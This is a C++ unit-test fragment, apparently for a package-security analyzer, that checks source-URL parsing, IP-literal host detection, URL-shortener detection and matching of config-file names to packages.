  CHECK(a.host == "example.org");
  CHECK_FALSE(a.vcs);
  const SourceEntry g = parse_source_entry("git+https://github.com/x/y.git#tag=v1");
  CHECK(g.vcs);
  CHECK(g.scheme == "https");
  CHECK(parse_source_entry("svn://x/y").vcs);
  const SourceEntry l = parse_source_entry("fix.patch");
  CHECK(l.scheme.empty());
  CHECK(l.file_name == "fix.patch");
  CHECK(parse_source_entry("http://[2001:db8:0:0:0:0:0:1]:80/x").host == "[2001:db8:0:0:0:0:0:1]");
  // makepkg splits "name::url" at the first "::", so does the analyzer.
  CHECK(parse_source_entry("http://[2001:db8::1]/x").scheme.empty());
  CHECK(parse_source_entry("https://${_mirror}/x.tar.gz").host.empty());
  CHECK(parse_source_entry("https://h/dir/x.tar.gz").file_name == "x.tar.gz");
  for (const char* ip : {"203.0.113.7", "127.1", "3232235777", "0x7f000001", "[::1]"}) {
    INFO(ip);
    CHECK(is_ip_literal_host(ip));
  }
  for (const char* host : {"example.org", "1password.com", "", "0xcafe.example"}) {
    INFO(host);
    CHECK_FALSE(is_ip_literal_host(host));
  }
  CHECK(is_url_shortener("bit.ly"));
  CHECK(is_url_shortener("www.tinyurl.com"));
  CHECK_FALSE(is_url_shortener("notbit.ly"));
  CHECK_FALSE(is_url_shortener("github.com"));
  CHECK(name_relates_to_package("20listchanges", "apt-listchanges"));
  CHECK(name_relates_to_package("php", "php8.2-common"));
  CHECK(name_relates_to_package("gdm-password", "gdm3"));
  CHECK(name_relates_to_package("lightdm-autologin", "lightdm"));
  CHECK(name_relates_to_package("99needrestart", "needrestart"));
  CHECK(name_relates_to_package("foo.conf", "foo"));
  CHECK_FALSE(name_relates_to_package("e2scrub_all", "e2fsprogs"));
  CHECK_FALSE(name_relates_to_package("backdoor", "packguard-fixture"));
  CHECK_FALSE(name_relates_to_package("ab", "abc-tools"));
  CHECK_FALSE(name_relates_to_package("", "x"));
}
